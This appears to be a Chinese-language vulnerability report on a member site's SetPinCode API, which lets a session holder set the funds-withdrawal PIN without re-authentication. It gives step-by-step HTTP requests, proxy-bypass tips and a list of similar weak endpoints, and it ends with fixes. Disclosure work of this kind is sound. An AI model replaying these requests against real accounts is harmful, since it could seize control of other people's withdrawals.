# MemberSite 系会员站 /api/AccountStrict/SetPinCode：资金 PIN 零再认证写入

## 0. 缺陷一句话
资金 PIN（提现/资金操作的第二因子）的写入端点只校验会话有效性与字段类型，不要求旧 PIN、不要求登录口令、不要求 OTP ——
请求体由客户端完全决定：`{"newPinCode":"<6位>"}` 一个键就够。

## 1. 前置
- 一个有效 `.EA` 会话：`POST /api/Site/SignInV2` 200 / `errorCode:0` 即下发 `.EA.Public` + `.EA.Private`。
- 目标账号当前 `hasPinCode=false`（账号从未设过 PIN；或用同账号邮箱收到的 6 位码走 `ResetPinCode` 清空）。
- 每条请求带唯一 `cb=` 查询参数，串行 ≥2.3s；`x-site-id: <站点号>`；`Content-Type: application/json`。
- 直连或裸 TCP 通道（`curl --noproxy '*'` / `requests trust_env=False` / `socks5h://`），**录制型 mitm 代理会改写响应导致全阴性假结论**。

## 2. 判据四步（缺任一步结论都不成立）

### S1 登录取会话
```
POST https://<HOST>/api/Site/SignInV2?cb=<uuid>
Content-Type: application/json

{"userName":"<自建账号>","userpwd":"<base64(口令)>"}
```
期望：`200 / 154B / {"data":null,"errorCodePrefix":"me","errorCode":0,...}` + `Set-Cookie: .EA.Public=...; .EA.Private=...`
响应头 `x-middleware-rewrite: http://membersite-bf-b1.api/api/Site/SignInV2?...` 证明真回源应用层（不是边缘伪造）。

### S2 基线：确认前置状态
```
POST /api/AccountStrict/GetCustProfile?cb=<uuid>
Cookie: .EA.Public=...; .EA.Private=...
Content-Type: application/json

{}
```
期望：`200 / ~1268B / errorCode 0`，`data.hasPinCode=false`。
同时记下 `twoFactorAuthenticationStatus` / `emailVerified` / `phoneVerified`（决定危害上限）。

### S3 决定性一击：只带 newPinCode
```
POST /api/AccountStrict/SetPinCode?cb=<uuid>
Cookie: .EA.Public=...; .EA.Private=...
Content-Type: application/json

{"newPinCode":"741963"}
```
期望：`200 / 142B / {"traceId":"...","errorCodePrefix":"me","errorCode":0,"message":"","args":null}`
请求体逐字只有 1 个键 —— 不含 `otp` / `OtpType` / `oldPinCode` / `password` / `verifyCode` / `captcha`。

### S4 跨请求回读（证明真落库，不是请求级回显）
再打一次 `GetCustProfile` → `data.hasPinCode` 由 `false` 翻为 `true`。
**这一步是本条的决定性判据**：只看到 200 不能证明写入，必须回读。

## 3. 差分负控（排除「任意请求体都回 ec0」的降级桩解释）
```
POST /api/AccountStrict/SetPinCode   {"pinCode":"741963"}     # 错误键名
→ 200 / 268B / {"errorCodePrefix":"me","errorCode":209,
                "message":"System error, please try again later. If the problem persists, please contact customer service."}
```
服务端强类型绑定严格：只有 `newPinCode` 被消费，错键名直接被拒。
⇒ 证明 S3 的 142B/ec0 是真实执行了设 PIN 逻辑，而不是恒成功桩。**这条负控必须做，否则会被质疑「所有请求都回成功」。**

## 4. 危害链（要说清边界）
缺陷本体：写面零再认证，请求体完全客户端可控。
实际危害：持任一泄露会话者对**尚未设置资金 PIN** 的账户，可直接把 PIN 设成已知值，
从而掌握该账户后续所有需要 PIN 的资金操作（提现确认）凭证；若该账户同时被改道收款卡，资金外流链最后一环（PIN 确认）也被攻方握有。

**未证 / 不声称**：未测 `hasPinCode=true`（已设 PIN）时 `SetPinCode` 是否也需要旧 PIN，
故**不声称可顶替或覆盖他人已设 PIN**。危害上限受「首次设定」这一状态约束 ⇒ 定 medium。

## 5. 相邻事实（省时间，别重复踩）
- `emailVerified=false` / `phoneVerified=false` 的账号，`SendResetPinCodeMessage {"OtpType":1}`（Email）仍能真实下发验证码并清空资金 PIN ⇒ 未验证邮箱即可作为资金 PIN 重置信道。
- Email 通道服务端回 `cooldownSeconds=0` / `isDailyLimitReached=false`，而前端对 Email 硬编码 210s 冷却 —— 服务端可能无频控（仅记嫌疑，未经连发验证，不要据此定级）。
- 与本族其它零再认证端点**对象不同、不得合并**：
  `SetProfile`（实名 AccountName+Birth_*）、`SetCustBankInfo`/`DelCustBankInfo`（收款卡）、`SetCustCryptoWallet`（usdtAddress）、`ResetPasswordV2`（登录口令）、`SignInTwoFactorAuth`（OTP 频控）。
  本条对象是**资金 PIN**（`newPinCode`），端点是 `SetPinCode`。

## 6. 修复方向
- `hasPinCode=true` 时必须校验旧 PIN；
- `hasPinCode=false` 的首次设定也应要求口令或 OTP 再认证；
- 变更后发送通知（邮件/短信）；
- 主体从会话 custId 取，禁止由请求体决定主体；
- 加失败计数与审计日志。